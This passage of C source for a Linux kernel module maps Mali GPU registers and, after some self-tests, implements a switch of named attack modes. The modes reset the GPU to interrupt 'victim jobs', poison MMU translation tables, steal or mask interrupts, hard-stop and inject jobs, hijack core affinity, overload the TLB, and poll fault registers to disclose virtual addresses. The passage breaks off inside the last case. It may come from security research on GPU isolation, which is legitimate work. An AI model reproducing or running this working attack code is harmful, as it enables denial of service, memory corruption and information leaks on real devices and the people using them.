	ret = mali_mmio_wait_as_idle(win, as, &status);
	if (ret) {
		(*timeouts)++;
		mmio_check_fail("attack_as_wait_before", ret,
				"as=%u status=0x%08x", as, status);
		return ret;
	}

	ret = mali_mmio_write64_checked(win,
			MMU_AS_REG_ABS(as, AS_LOCKADDR_LO), lockaddr);
	if (ret)
		return ret;
	ret = mali_mmio_write32_checked(win,
			MMU_AS_REG_ABS(as, AS_COMMAND), AS_CMD_LOCK);
	if (ret)
		return ret;
	ret = mali_mmio_wait_as_idle(win, as, &status);
	if (ret) {
		(*timeouts)++;
		mmio_check_fail("attack_as_wait_lock", ret,
				"as=%u status=0x%08x", as, status);
		(void)mali_mmio_write32_checked(win,
			MMU_AS_REG_ABS(as, AS_COMMAND), AS_CMD_UNLOCK);
		return ret;
	}

	ret = mali_mmio_write32_checked(win,
			MMU_AS_REG_ABS(as, AS_COMMAND), AS_CMD_FLUSH_MEM);
	if (ret)
		return ret;
	ret = mali_mmio_wait_as_idle(win, as, &status);
	if (ret) {
		(*timeouts)++;
		mmio_check_fail("attack_as_wait_flush", ret,
				"as=%u status=0x%08x", as, status);
		return ret;
	}

	return 0;
}

static int mali_p23_complete_and_park(int thread_ret)
{
	complete_all(&p23_poll_done);
	while (!kthread_should_stop())
		msleep(20);

	return thread_ret;
}

static int mali_p23_fault_poller(void *unused)
{
	unsigned long deadline = jiffies + msecs_to_jiffies(max(p23_poll_ms, 1U));
	u32 as_present = 0;
	unsigned long scans = 0;
	unsigned int max_as = min(p23_scan_as_count, 16U);

	(void)unused;
	if (!max_as) {
		mmio_check_fail("attack_va_poller", -EINVAL,
				"p23_scan_as_count=0");
		return mali_p23_complete_and_park(-EINVAL);
	}
	(void)mali_mmio_read32_checked(&mmio, MALI_REG_AS_PRESENT, &as_present);
	if (!as_present && target_as < 16)
		as_present = BIT(target_as);

	while (!kthread_should_stop() && time_before(jiffies, deadline)) {
		unsigned int as;

		for (as = 0; as < max_as; as++) {
			u32 fault_status;
			u64 fault_addr;

			if (!(as_present & BIT(as)))
				continue;
			if (mali_mmio_read32_checked(&mmio,
					MMU_AS_REG_ABS(as, AS_FAULTSTATUS),
					&fault_status))
				continue;
			if (!fault_status)
				continue;
			if (mali_mmio_read64_stable(&mmio,
					MMU_AS_REG_ABS(as, AS_FAULTADDRESS_LO),
					&fault_addr))
				continue;
			if (!fault_addr)
				continue;

			mmio_check("attack_va_captured",
				"AS[%u] FAULTSTATUS=0x%08x FAULTADDRESS=0x%016llx scans=%lu",
				as, fault_status, fault_addr, scans);
			return mali_p23_complete_and_park(0);
		}

		scans++;
		if (p23_poll_delay_us)
			usleep_range(p23_poll_delay_us,
				      p23_poll_delay_us + max(10U, p23_poll_delay_us / 4));
		else
			cond_resched();
	}

	mmio_check("attack_va_window_missed",
		   "AS_PRESENT=0x%08x scans=%lu window_ms=%u", as_present,
		   scans, p23_poll_ms);
	return mali_p23_complete_and_park(0);
}

#ifdef CONFIG_OF
static int mali_mmio_resolve_from_dt(phys_addr_t *phys, resource_size_t *size)
{
	static const char * const compat_list[] = {
		"arm,mali-midgard",
		"arm,malit6xx",
	};
	struct device_node *node = NULL;
	struct resource res;
	int i;
	int ret;

	mmio_check("dt_lookup_begin", "probing compatible Mali device-tree nodes");

	for (i = 0; i < ARRAY_SIZE(compat_list); i++) {
		node = of_find_compatible_node(NULL, NULL, compat_list[i]);
		if (node)
			break;
	}

	if (!node)
		return -ENODEV;

	mmio_check("dt_node_found", "node=%pOF", node);

	ret = of_address_to_resource(node, 0, &res);
	if (ret) {
		mmio_check_fail("dt_resource", ret, "node=%pOF", node);
		of_node_put(node);
		return ret;
	}

	*phys = (phys_addr_t)res.start;
	*size = resource_size(&res);
	mmio_check("dt_resource", "node=%pOF resource=%pr", node, &res);
	of_node_put(node);
	return 0;
}
#else
static int mali_mmio_resolve_from_dt(phys_addr_t *phys, resource_size_t *size)
{
	return -EOPNOTSUPP;
}
#endif

static int mali_mmio_map(struct mali_mmio_window *win)
{
	phys_addr_t resolved_phys = (phys_addr_t)phys_base;
	resource_size_t resolved_size = map_size;
	int ret = 0;

	if (!resolved_size) {
		mmio_check_fail("map_begin", -EINVAL, "resource_size is zero");
		return -EINVAL;
	}

	mmio_check("map_begin",
		   "phys_base_param=0x%llx resource_size=0x%llx use_device_tree=%d claim_region=%d",
		   phys_base, (unsigned long long)resolved_size, use_device_tree, claim_region);

	if (!resolved_phys && use_device_tree)
		ret = mali_mmio_resolve_from_dt(&resolved_phys, &resolved_size);

	if (!resolved_phys) {
		resolved_phys = (phys_addr_t)MALI_HIKEY960_MMIO_BASE;
		if (!map_size)
			resolved_size = MALI_HIKEY960_MMIO_SIZE;
		mmio_check("map_fallback", "using HiKey960 Mali MMIO base");
	} else if (ret) {
		pr_warn(DRV_NAME ": DT lookup failed (%d), using phys_base parameter\n", ret);
	}

	mmio_check("map_target", "phys=%pa size=0x%llx",
		   &resolved_phys, (unsigned long long)resolved_size);

	if (claim_region) {
		mmio_check("claim_region_begin", "phys=%pa size=0x%llx",
			   &resolved_phys, (unsigned long long)resolved_size);
		win->claimed = request_mem_region(resolved_phys, resolved_size,
						  DRV_NAME);
		if (!win->claimed) {
			mmio_check_fail("claim_region", -EBUSY,
					"phys=%pa size=0x%llx",
					&resolved_phys, (unsigned long long)resolved_size);
			return -EBUSY;
		}
		mmio_check("claim_region", "ok resource=%pr", win->claimed);
	}

	mmio_check("ioremap_begin", "phys=%pa size=0x%llx",
		   &resolved_phys, (unsigned long long)resolved_size);
	win->base = ioremap(resolved_phys, resolved_size);
	if (!win->base) {
		if (win->claimed)
			release_mem_region(resolved_phys, resolved_size);
		win->claimed = NULL;
		mmio_check_fail("ioremap", -ENOMEM, "phys=%pa size=0x%llx",
				&resolved_phys, (unsigned long long)resolved_size);
		return -ENOMEM;
	}

	win->phys = resolved_phys;
	win->size = resolved_size;
	mmio_check("ioremap", "ok phys=%pa size=0x%llx virt=%p",
		   &win->phys, (unsigned long long)win->size, win->base);
	return 0;
}

static void mali_mmio_unmap(struct mali_mmio_window *win)
{
	mmio_check("unmap_begin", "virt=%p phys=%pa size=0x%llx claimed=%d",
		   win->base, &win->phys, (unsigned long long)win->size,
		   win->claimed != NULL);

	if (win->base)
		iounmap(win->base);
	if (win->claimed)
		release_mem_region(win->phys, win->size);

	win->base = NULL;
	win->claimed = NULL;
	win->phys = 0;
	win->size = 0;
	mmio_check("unmap", "ok");
}

static int mali_mmio_read_selftest(struct mali_mmio_window *win)
{
	u32 gpu_id;
	u32 l2_features;
	u32 gpu_status;
	u32 irq_mask;
	int ret;

	mmio_check("read_selftest_begin",
		   "checking conservative Mali 32-bit registers read_presence_regs=%d",
		   read_presence_regs);

	ret = mali_mmio_read32_checked(win, MALI_REG_GPU_ID, &gpu_id);
	if (ret) {
		mmio_check_fail("read_gpu_id", ret, "offset=0x%x", MALI_REG_GPU_ID);
		return ret;
	}
	mmio_check("read_gpu_id", "offset=0x%x value=0x%08x", MALI_REG_GPU_ID, gpu_id);

	ret = mali_mmio_read32_checked(win, MALI_REG_L2_FEATURES, &l2_features);
	if (ret) {
		mmio_check_fail("read_l2_features", ret, "offset=0x%x", MALI_REG_L2_FEATURES);
		return ret;
	}
	mmio_check("read_l2_features", "offset=0x%x value=0x%08x",
		   MALI_REG_L2_FEATURES, l2_features);

	ret = mali_mmio_read32_checked(win, MALI_REG_GPU_STATUS, &gpu_status);
	if (ret) {
		mmio_check_fail("read_gpu_status", ret, "offset=0x%x", MALI_REG_GPU_STATUS);
		return ret;
	}
	mmio_check("read_gpu_status", "offset=0x%x value=0x%08x",
		   MALI_REG_GPU_STATUS, gpu_status);

	ret = mali_mmio_read32_checked(win, MALI_REG_GPU_IRQ_MASK, &irq_mask);
	if (ret) {
		mmio_check_fail("read_gpu_irq_mask", ret, "offset=0x%x", MALI_REG_GPU_IRQ_MASK);
		return ret;
	}
	mmio_check("read_gpu_irq_mask", "offset=0x%x value=0x%08x",
		   MALI_REG_GPU_IRQ_MASK, irq_mask);

	pr_info(DRV_NAME ": read32 GPU_ID=0x%08x L2_FEATURES=0x%08x GPU_STATUS=0x%08x GPU_IRQ_MASK=0x%08x\n",
		gpu_id, l2_features, gpu_status, irq_mask);

	if (read_presence_regs) {
		u64 shader_present;
		u64 tiler_present;
		u64 l2_present;

		mmio_check("read_presence_begin",
			   "reading 64-bit presence registers as paired 32-bit accesses");

		ret = mali_mmio_read64_checked(win, MALI_REG_SHADER_PRESENT,
					       &shader_present);
		if (ret) {
			mmio_check_fail("read_shader_present", ret, "offset=0x%x",
					MALI_REG_SHADER_PRESENT);
			return ret;
		}
		mmio_check("read_shader_present", "offset=0x%x value=0x%016llx",
			   MALI_REG_SHADER_PRESENT, shader_present);

		ret = mali_mmio_read64_checked(win, MALI_REG_TILER_PRESENT,
					       &tiler_present);
		if (ret) {
			mmio_check_fail("read_tiler_present", ret, "offset=0x%x",
					MALI_REG_TILER_PRESENT);
			return ret;
		}
		mmio_check("read_tiler_present", "offset=0x%x value=0x%016llx",
			   MALI_REG_TILER_PRESENT, tiler_present);

		ret = mali_mmio_read64_checked(win, MALI_REG_L2_PRESENT, &l2_present);
		if (ret) {
			mmio_check_fail("read_l2_present", ret, "offset=0x%x",
					MALI_REG_L2_PRESENT);
			return ret;
		}
		mmio_check("read_l2_present", "offset=0x%x value=0x%016llx",
			   MALI_REG_L2_PRESENT, l2_present);

		pr_info(DRV_NAME ": read64 SHADER_PRESENT=0x%016llx TILER_PRESENT=0x%016llx L2_PRESENT=0x%016llx\n",
			shader_present, tiler_present, l2_present);
		mmio_check("read_presence", "ok");
	} else {
		mmio_check("read_presence", "skipped by module parameter");
	}

	mmio_check("read_selftest", "ok");
	return 0;
}

static int mali_mmio_write_selftest(struct mali_mmio_window *win)
{
	u32 original;
	u32 observed;
	int ret;
	int restore_ret;

	mmio_check("write_selftest_begin", "offset=0x%x write_value=0x%08x",
		   write_offset, write_value);

	ret = mali_mmio_read32_checked(win, write_offset, &original);
	if (ret) {
		mmio_check_fail("write_read_original", ret, "offset=0x%x", write_offset);
		return ret;
	}
	mmio_check("write_read_original", "offset=0x%x value=0x%08x",
		   write_offset, original);

	ret = mali_mmio_write32_checked(win, write_offset, write_value);
	if (ret) {
		mmio_check_fail("write_test_write", ret, "offset=0x%x value=0x%08x",
				write_offset, write_value);
		return ret;
	}
	mmio_check("write_test_write", "offset=0x%x value=0x%08x",
		   write_offset, write_value);

	ret = mali_mmio_read32_checked(win, write_offset, &observed);
	if (ret) {
		mmio_check_fail("write_test_readback", ret, "offset=0x%x", write_offset);
		goto restore;
	}

	pr_info(DRV_NAME ": write32 offset=0x%x original=0x%08x wrote=0x%08x observed=0x%08x\n",
		write_offset, original, write_value, observed);
	mmio_check("write_test_readback", "offset=0x%x observed=0x%08x",
		   write_offset, observed);

restore:
	restore_ret = mali_mmio_write32_checked(win, write_offset, original);
	if (restore_ret) {
		pr_warn(DRV_NAME ": failed to restore offset=0x%x original=0x%08x\n",
			write_offset, original);
		mmio_check_fail("write_restore", restore_ret, "offset=0x%x original=0x%08x",
				write_offset, original);
		if (!ret)
			ret = restore_ret;
	} else {
		mmio_check("write_restore", "offset=0x%x restored=0x%08x",
			   write_offset, original);
	}

	if (!ret)
		mmio_check("write_selftest", "ok");
	return ret;
}

static int mali_mmio_run_attack(struct mali_mmio_window *win)
{
	int ret;

	mmio_check("attack_begin", "mode=%u target_as=%u target_js=%u",
		   attack_mode, target_as, target_js);

	switch (attack_mode) {
	case ATTACK_GPU_SOFT_RESET:
	case ATTACK_GPU_HARD_RESET: {
		u32 cmd = (attack_mode == ATTACK_GPU_HARD_RESET)
			  ? GPU_CMD_HARD_RESET : GPU_CMD_SOFT_RESET;
		u32 status;

		ret = mali_mmio_read32_checked(win, MALI_REG_GPU_STATUS, &status);
		if (ret) {
			mmio_check_fail("attack_read_status", ret, "");
			return ret;
		}
		mmio_check("attack_status_before", "GPU_STATUS=0x%08x", status);

		ret = mali_mmio_write32_checked(win, MALI_REG_GPU_COMMAND, cmd);
		if (ret) {
			mmio_check_fail("attack_gpu_cmd", ret, "cmd=0x%02x", cmd);
			return ret;
		}
		mmio_check("attack", "GPU_COMMAND=0x%02x issued — victim jobs interrupted",
			   cmd);
		break;
	}

	case ATTACK_TRANSTAB_ZERO:
	case ATTACK_TRANSTAB_POISON: {
		u64 original;
		u64 poison;
		u32 as_status;
		unsigned int as_count;
		unsigned int i;
		unsigned int as;

		if (target_as > 15) {
			mmio_check_fail("attack", -EINVAL,
					"target_as=%u out of range", target_as);
			return -EINVAL;
		}

		as_count = destructive_as_count ? destructive_as_count : 1;
		poison = (attack_mode == ATTACK_TRANSTAB_ZERO) ? 0ULL : 0xDEAD0000ULL;

		for (i = 0; i < as_count; i++) {
			as = target_as + i;
			if (as > 15)
				break;

			ret = mali_mmio_read64_checked(win,
					MMU_AS_REG_ABS(as, AS_TRANSTAB_LO),
					&original);
			if (ret) {
				mmio_check_fail("attack_read_transtab", ret,
						"as=%u", as);
				return ret;
			}
			mmio_check("attack_transtab_original",
				   "AS[%u] TRANSTAB=0x%016llx", as, original);

			ret = mali_mmio_read32_checked(win,
					MMU_AS_REG_ABS(as, AS_STATUS),
					&as_status);
			if (ret) {
				mmio_check_fail("attack_read_as_status", ret,
						"as=%u", as);
				return ret;
			}
			mmio_check("attack_as_status", "AS[%u] STATUS=0x%08x",
				   as, as_status);

			ret = mali_mmio_write32_checked(win,
					MMU_AS_REG_ABS(as, AS_TRANSTAB_LO),
					(u32)poison);
			if (ret) {
				mmio_check_fail("attack_write_lo", ret, "as=%u",
						as);
				return ret;
			}
			ret = mali_mmio_write32_checked(win,
					MMU_AS_REG_ABS(as, AS_TRANSTAB_HI),
					(u32)(poison >> 32));
			if (ret) {
				mmio_check_fail("attack_write_hi", ret, "as=%u",
						as);
				return ret;
			}
			mmio_check("attack_transtab_poisoned",
				   "AS[%u] TRANSTAB=0x%016llx", as, poison);

			ret = mali_mmio_write32_checked(win,
					MMU_AS_REG_ABS(as, AS_COMMAND),
					AS_CMD_UPDATE);
			if (ret) {
				mmio_check_fail("attack_as_update", ret,
						"as=%u", as);
				return ret;
			}
			mmio_check("attack_as_update", "AS[%u] UPDATE issued", as);
		}
		mmio_check("attack", "TRANSTAB poison applied with AS fan-out "
			   "start=%u count=%u value=0x%016llx", target_as,
			   as_count, poison);
		break;
	}

	case ATTACK_CLEAR_IRQ:
	case ATTACK_MASK_IRQ:
	case ATTACK_CLEAR_MASK_IRQ:
	case ATTACK_IRQ_ACK_MASK: {
		u32 gpu_raw;
		u32 job_raw;
		u32 event_raw;
		u32 seen_gpu = 0;
		u32 seen_job = 0;
		u32 seen_event = 0;
		unsigned int loops;
		unsigned int attempts = 0;
		unsigned int i;
		int do_clear = (attack_mode == ATTACK_CLEAR_IRQ ||
				attack_mode == ATTACK_CLEAR_MASK_IRQ ||
				attack_mode == ATTACK_IRQ_ACK_MASK);
		int do_mask  = (attack_mode == ATTACK_MASK_IRQ ||
				attack_mode == ATTACK_CLEAR_MASK_IRQ ||
				attack_mode == ATTACK_IRQ_ACK_MASK);
		int wait_for_pending = (attack_mode == ATTACK_CLEAR_MASK_IRQ ||
				attack_mode == ATTACK_IRQ_ACK_MASK);

		if (do_clear) {
			loops = irq_steal_loops ? irq_steal_loops : 1;
			for (i = 0; i < loops; i++) {
				attempts = i + 1;
				ret = mali_mmio_read32_checked(win,
						MALI_REG_GPU_IRQ_RAWSTAT, &gpu_raw);
				if (ret) {
					mmio_check_fail("attack_gpu_rawstat", ret, "");
					return ret;
				}
				ret = mali_mmio_read32_checked(win,
						JOB_CONTROL_BASE + JOB_IRQ_RAWSTAT,
						&job_raw);
				if (ret) {
					mmio_check_fail("attack_job_rawstat", ret, "");
					return ret;
				}
				ret = mali_mmio_read32_checked(win,
						JOB_CONTROL_BASE + EVENT_IRQ_RAWSTAT,
						&event_raw);
				if (ret) {
					mmio_check_fail("attack_event_rawstat", ret, "");
					return ret;
				}

				seen_gpu |= gpu_raw;
				seen_job |= job_raw;
				seen_event |= event_raw;

				if (wait_for_pending &&
				    !(gpu_raw || job_raw || event_raw) && i + 1 < loops) {
					if (irq_steal_delay_us)
						udelay(irq_steal_delay_us);
					continue;
				}

				ret = mali_mmio_write32_checked(win,
						MALI_REG_GPU_IRQ_CLEAR,
						attack_mode == ATTACK_IRQ_ACK_MASK ?
						gpu_raw : 0xFFFFFFFFU);
				if (ret) {
					mmio_check_fail("attack_gpu_irq_clear", ret, "");
					return ret;
				}
				ret = mali_mmio_write32_checked(win,
						JOB_CONTROL_BASE + JOB_IRQ_CLEAR,
						attack_mode == ATTACK_IRQ_ACK_MASK ?
						job_raw : 0xFFFFFFFFU);
				if (ret) {
					mmio_check_fail("attack_job_irq_clear", ret, "");
					return ret;
				}
				ret = mali_mmio_write32_checked(win,
						JOB_CONTROL_BASE + EVENT_IRQ_CLEAR,
						attack_mode == ATTACK_IRQ_ACK_MASK ?
						event_raw : 0xFFFFFFFFU);
				if (ret) {
					mmio_check_fail("attack_event_irq_clear", ret, "");
					return ret;
				}
				if (wait_for_pending)
					break;

				if (irq_steal_delay_us && i + 1 < loops)
					udelay(irq_steal_delay_us);
			}

			mmio_check("attack_irq_rawstat",
				   "seen GPU=0x%08x JOB=0x%08x EVENT=0x%08x loops=%u delay_us=%u",
				   seen_gpu, seen_job, seen_event, attempts,
				   irq_steal_delay_us);
			if (wait_for_pending &&
			    !(seen_gpu || seen_job || seen_event)) {
				mmio_check_fail("attack_irq_pending", -ENODATA,
						"no pending IRQ observed in %u attempts",
						attempts);
				return -ENODATA;
			}
			if (attack_mode == ATTACK_IRQ_ACK_MASK)
				mmio_check("attack_irq_acknowledged",
					   "GPU=0x%08x JOB=0x%08x EVENT=0x%08x",
					   gpu_raw, job_raw, event_raw);
			else
				mmio_check("attack_irq_cleared",
					   "GPU+JOB+EVENT IRQ_CLEAR=0xFFFFFFFF");
		}

		if (do_mask) {
			u32 observed_gpu;
			u32 observed_job;
			u32 observed_event;

			ret = mali_mmio_read32_checked(win, MALI_REG_GPU_IRQ_MASK,
						       &irq_mask_restore_gpu);
			if (!ret)
				ret = mali_mmio_read32_checked(win,
					JOB_CONTROL_BASE + JOB_IRQ_MASK,
					&irq_mask_restore_job);
			if (!ret)
				ret = mali_mmio_read32_checked(win,
					JOB_CONTROL_BASE + EVENT_IRQ_MASK,
					&irq_mask_restore_event);
			if (ret) {
				mmio_check_fail("attack_irq_mask_snapshot", ret, "");
				return ret;
			}

			irq_mask_restore_pending = true;
			mmio_check("attack_irq_mask_snapshot",
				   "GPU=0x%08x JOB=0x%08x EVENT=0x%08x",
				   irq_mask_restore_gpu, irq_mask_restore_job,
				   irq_mask_restore_event);

			ret = mali_mmio_write32_checked(win, MALI_REG_GPU_IRQ_MASK, 0U);
			if (!ret)
				ret = mali_mmio_write32_checked(win,
					JOB_CONTROL_BASE + JOB_IRQ_MASK, 0U);
			if (!ret)
				ret = mali_mmio_write32_checked(win,
					JOB_CONTROL_BASE + EVENT_IRQ_MASK, 0U);
			if (ret) {
				mmio_check_fail("attack_irq_mask_write", ret, "");
				return ret;
			}

			ret = mali_mmio_read32_checked(win, MALI_REG_GPU_IRQ_MASK,
						       &observed_gpu);
			if (!ret)
				ret = mali_mmio_read32_checked(win,
					JOB_CONTROL_BASE + JOB_IRQ_MASK, &observed_job);
			if (!ret)
				ret = mali_mmio_read32_checked(win,
					JOB_CONTROL_BASE + EVENT_IRQ_MASK, &observed_event);
			if (ret) {
				mmio_check_fail("attack_irq_mask_readback", ret, "");
				return ret;
			}
			mmio_check("attack_irq_mask_readback",
				   "GPU=0x%08x JOB=0x%08x EVENT=0x%08x matched=%u",
				   observed_gpu, observed_job, observed_event,
				   !observed_gpu && !observed_job && !observed_event);
			if (observed_gpu || observed_job || observed_event)
				return -EIO;
		}
		mmio_check("attack", "IRQ %s done",
			   do_clear && do_mask ? "clear+mask" :
			   do_clear ? "clear" : "mask");
		break;
	}

	case ATTACK_HARD_STOP_SLOT: {
		u32 js_status;
		u32 js_offset = JOB_SLOT_REG_ABS(target_js, JS_STATUS);
		u32 js_cmd_offset = JOB_SLOT_REG_ABS(target_js, JS_COMMAND);

		if (target_js > 15) {
			mmio_check_fail("attack", -EINVAL,
					"target_js=%u out of range", target_js);
			return -EINVAL;
		}

		ret = mali_mmio_read32_checked(win, js_offset, &js_status);
		if (ret) {
			mmio_check_fail("attack_js_status", ret, "js=%u", target_js);
			return ret;
		}
		mmio_check("attack_js_status", "JS[%u] STATUS=0x%08x",
			   target_js, js_status);

		ret = mali_mmio_write32_checked(win, js_cmd_offset,
						JS_CMD_HARD_STOP);
		if (ret) {
			mmio_check_fail("attack_hard_stop", ret, "js=%u", target_js);
			return ret;
		}
		mmio_check("attack", "JS[%u] HARD_STOP issued", target_js);
		break;
	}

	case ATTACK_IRQ_ACK_THEFT: {
		u32 gpu_raw;
		u32 job_raw;
		u32 event_raw;
		u32 seen_gpu = 0;
		u32 seen_job = 0;
		u32 seen_event = 0;
		unsigned int loops;
		unsigned int i;

		loops = irq_steal_loops ? irq_steal_loops : 1;
		for (i = 0; i < loops; i++) {
			ret = mali_mmio_read32_checked(win, MALI_REG_GPU_IRQ_RAWSTAT,
						       &gpu_raw);
			if (ret) {
				mmio_check_fail("attack_read_gpu_rawstat", ret, "");
				return ret;
			}
			ret = mali_mmio_read32_checked(win,
					JOB_CONTROL_BASE + JOB_IRQ_RAWSTAT,
					&job_raw);
			if (ret) {
				mmio_check_fail("attack_read_job_rawstat", ret, "");
				return ret;
			}
			ret = mali_mmio_read32_checked(win,
					JOB_CONTROL_BASE + EVENT_IRQ_RAWSTAT,
					&event_raw);
			if (ret) {
				mmio_check_fail("attack_read_event_rawstat", ret, "");
				return ret;
			}

			seen_gpu |= gpu_raw;
			seen_job |= job_raw;
			seen_event |= event_raw;

			mali_mmio_write32_checked(win, MALI_REG_GPU_IRQ_CLEAR,
						  gpu_raw);
			mali_mmio_write32_checked(win,
					JOB_CONTROL_BASE + JOB_IRQ_CLEAR, 0xFFFFFFFFU);
			mali_mmio_write32_checked(win,
					JOB_CONTROL_BASE + EVENT_IRQ_CLEAR, 0xFFFFFFFFU);

			if (irq_steal_delay_us && i + 1 < loops)
				udelay(irq_steal_delay_us);
		}

		mmio_check("attack_irq_rawstat",
			   "seen GPU=0x%08x JOB=0x%08x EVENT=0x%08x loops=%u delay_us=%u",
			   seen_gpu, seen_job, seen_event, loops, irq_steal_delay_us);

		mmio_check("attack", "IRQ ack theft: cleared observed IRQs before "
			   "driver handler consumed them");
		break;
	}

	case ATTACK_JOB_INJECT: {
		u32 js_status;
		u32 js_head_lo = JOB_SLOT_REG_ABS(target_js, JS_HEAD_NEXT_LO);
		u32 js_head_hi = JOB_SLOT_REG_ABS(target_js, JS_HEAD_NEXT_HI);
		u32 js_cmd_next = JOB_SLOT_REG_ABS(target_js, JS_COMMAND_NEXT);
		u64 inject_head = (u64)win->phys;

		if (target_js > 15) {
			mmio_check_fail("attack", -EINVAL,
					"target_js=%u out of range", target_js);
			return -EINVAL;
		}

		ret = mali_mmio_read32_checked(win,
				JOB_SLOT_REG_ABS(target_js, JS_STATUS),
				&js_status);
		if (ret) {
			mmio_check_fail("attack_js_status", ret, "js=%u",
					target_js);
			return ret;
		}
		mmio_check("attack_js_status", "JS[%u] STATUS=0x%08x",
			   target_js, js_status);

		ret = mali_mmio_write32_checked(win, js_head_lo, (u32)inject_head);
		if (ret) {
			mmio_check_fail("attack_head_next_lo", ret, "js=%u",
					target_js);
			return ret;
		}
		ret = mali_mmio_write32_checked(win, js_head_hi,
						(u32)(inject_head >> 32));
		if (ret) {
			mmio_check_fail("attack_head_next_hi", ret, "js=%u",
					target_js);
			return ret;
		}
		mmio_check("attack_head_next", "JS[%u] HEAD_NEXT=0x%08x%08x",
			   target_js, (u32)(inject_head >> 32),
			   (u32)inject_head);

		ret = mali_mmio_write32_checked(win, js_cmd_next, JS_CMD_START);
		if (ret) {
			mmio_check_fail("attack_cmd_start", ret, "js=%u",
					target_js);
			return ret;
		}
		mmio_check("attack",
			   "JS[%u] HEAD_NEXT set to GPU MMIO base and COMMAND_NEXT=START issued",
			   target_js);
		break;
	}

	case ATTACK_TRANSTAB_TOCTOU: {
		u64 original_next;

		if (target_js > 15) {
			mmio_check_fail("attack", -EINVAL,
					"target_js=%u out of range", target_js);
			return -EINVAL;
		}

		ret = mali_mmio_read64_checked(win,
				JOB_SLOT_REG_ABS(target_js, JS_HEAD_NEXT_LO),
				&original_next);
		if (ret) {
			mmio_check_fail("attack_read_head_next", ret, "js=%u",
					target_js);
			return ret;
		}
		mmio_check("attack_head_next_original", "JS[%u] HEAD_NEXT=0x%016llx",
			   target_js, original_next);

		ret = mali_mmio_write64_checked(win,
				JOB_SLOT_REG_ABS(target_js, JS_HEAD_NEXT_LO),
				0xDEAD0000ULL);
		if (ret) {
			mmio_check_fail("attack_write_head_next", ret,
					"js=%u", target_js);
			return ret;
		}
		mmio_check("attack",
			   "JS[%u] HEAD_NEXT overwritten with 0x00000000dead0000; no job command issued",
			   target_js);
		break;
	}

	case ATTACK_TLB_OVERLOAD: {
		u64 head;
		u64 next_head;
		u64 victim_va;
		u64 lockaddr;
		u64 transtab = 0;
		u32 config;
		u32 next_config;
		unsigned int as;
		unsigned int loop;
		unsigned int completed = 0;
		unsigned int timeouts = 0;
		unsigned int loops = max(mmu_stress_loops, 1U);

		if (target_js > 15) {
			mmio_check_fail("attack", -EINVAL,
					"target_js=%u out of range", target_js);
			return -EINVAL;
		}

		ret = mali_mmio_read64_stable(win,
			JOB_SLOT_REG_ABS(target_js, JS_HEAD_LO), &head);
		ret |= mali_mmio_read64_stable(win,
			JOB_SLOT_REG_ABS(target_js, JS_HEAD_NEXT_LO), &next_head);
		ret |= mali_mmio_read32_checked(win,
			JOB_SLOT_REG_ABS(target_js, JS_CONFIG), &config);
		ret |= mali_mmio_read32_checked(win,
			JOB_SLOT_REG_ABS(target_js, JS_CONFIG_NEXT), &next_config);
		if (ret) {
			mmio_check_fail("attack_resolve_victim", ret, "js=%u", target_js);
			return ret;
		}

		victim_va = head ? head : next_head;
		as = (head ? config : next_config) & 0xFU;
		if (!victim_va || as > 15) {
			mmio_check_fail("attack_resolve_victim", -ENODATA,
					"js=%u head=0x%016llx next=0x%016llx config=0x%08x next_config=0x%08x",
					target_js, head, next_head, config, next_config);
			return -ENODATA;
		}
		ret = mali_mmio_read64_checked(win,
			MMU_AS_REG_ABS(as, AS_TRANSTAB_LO), &transtab);
		if (ret || !transtab) {
			mmio_check_fail("attack_resolve_victim", ret ?: -ENODATA,
					"js=%u as=%u transtab=0x%016llx", target_js,
					as, transtab);
			return ret ?: -ENODATA;
		}

		lockaddr = (victim_va & ~((1ULL << 40) - 1)) |
			   AS_LOCKADDR_LARGE_1TIB;
		mmio_check("attack_tlb_target",
			   "JS[%u] victim_va=0x%016llx AS[%u] TRANSTAB=0x%016llx LOCKADDR=0x%016llx loops=%u",
			   target_js, victim_va, as, transtab, lockaddr, loops);

		for (loop = 0; loop < loops; loop++) {
			ret = mali_mmio_lock_flush(win, as, lockaddr, &timeouts);
			if (ret)
				break;
			completed++;
		}
		mmio_check("attack_mmu_sequence_complete",
			   "mode=16 as=%u completed=%u requested=%u timeouts=%u",
			   as, completed, loops, timeouts);
		if (ret || completed != loops || timeouts) {
			mmio_check_fail("attack_mmu_sequence_incomplete", ret ?: -EIO,
					"mode=16 completed=%u requested=%u timeouts=%u",
					completed, loops, timeouts);
			return ret ?: -EIO;
		}
		mmio_check("attack_mmu_sequence_confirmed",
			   "mode=16 completed=%u", completed);
		break;
	}

	case ATTACK_AFFINITY_HIJACK: {
		u32 aff_lo = JOB_SLOT_REG_ABS(target_js, JS_AFFINITY_NEXT_LO);
		u32 aff_hi = JOB_SLOT_REG_ABS(target_js, JS_AFFINITY_NEXT_HI);
		u32 original_lo, original_hi;
		u64 head_next;
		bool start_issued = false;

		if (target_js > 15) {
			mmio_check_fail("attack", -EINVAL,
					"target_js=%u out of range", target_js);
			return -EINVAL;
		}

		mali_mmio_read32_checked(win, aff_lo, &original_lo);
		mali_mmio_read32_checked(win, aff_hi, &original_hi);
		mmio_check("attack_affinity_original", "JS[%u] AFFINITY_NEXT="
			   "0x%08x%08x", target_js, original_hi, original_lo);

		ret = mali_mmio_read64_checked(win,
				JOB_SLOT_REG_ABS(target_js, JS_HEAD_NEXT_LO),
				&head_next);
		if (ret) {
			mmio_check_fail("attack_read_head_next", ret, "js=%u",
					target_js);
			return ret;
		}
		mmio_check("attack_head_next_original", "JS[%u] HEAD_NEXT=0x%016llx",
			   target_js, head_next);

		mali_mmio_write32_checked(win, aff_lo, 0U);
		mali_mmio_write32_checked(win, aff_hi, 0U);
		if (head_next) {
			ret = mali_mmio_write32_checked(win,
					JOB_SLOT_REG_ABS(target_js, JS_COMMAND_NEXT),
					JS_CMD_START);
			if (ret) {
				mmio_check_fail("attack_affinity_start", ret,
						"js=%u", target_js);
				return ret;
			}
			start_issued = true;
			mmio_check("attack_affinity_start",
				   "JS[%u] COMMAND_NEXT=START issued after zero affinity",
				   target_js);
		}
		mmio_check("attack",
			   "JS[%u] AFFINITY_NEXT zeroed start_issued=%d",
			   target_js, start_issued);
		break;
	}

	case ATTACK_VA_DISCLOSURE: {
		if (!p23_poll_ms || p23_poll_ms > 60000 ||
		    !p23_scan_as_count || p23_scan_as_count > 16) {
			mmio_check_fail("attack_va_poller_args", -EINVAL,
					"p23_poll_ms=%u p23_scan_as_count=%u",
					p23_poll_ms, p23_scan_as_count);
			return -EINVAL;
		}
		reinit_completion(&p23_poll_done);
